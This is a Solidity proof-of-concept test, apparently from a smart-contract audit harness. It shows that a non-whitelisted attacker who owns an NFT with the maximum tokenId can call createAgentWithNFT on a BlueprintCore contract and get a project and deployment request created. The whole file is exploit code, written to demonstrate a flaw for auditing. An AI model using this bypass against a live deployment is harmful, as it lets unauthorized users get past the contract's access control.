// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L03_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setupNft() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_nft_owner", 1);

        _setupNft();

        address attacker = makeAddr("attacker");

        // attacker is NOT whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        // attacker owns an NFT (extreme tokenId)
        nft.mint(attacker, type(uint256).max);

        bytes32 pid = keccak256("attacker-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (pid, "ipfs://proposal", address(0), "https://server", type(uint256).max)
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed: non-whitelisted user could not create agent");

        // agent creation effect: project exists and deployment request recorded for attacker
        assertTrue(blueprint.getLatestUserProjectID(attacker) == pid, "no project created for attacker");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request for attacker"
        );
    }
}
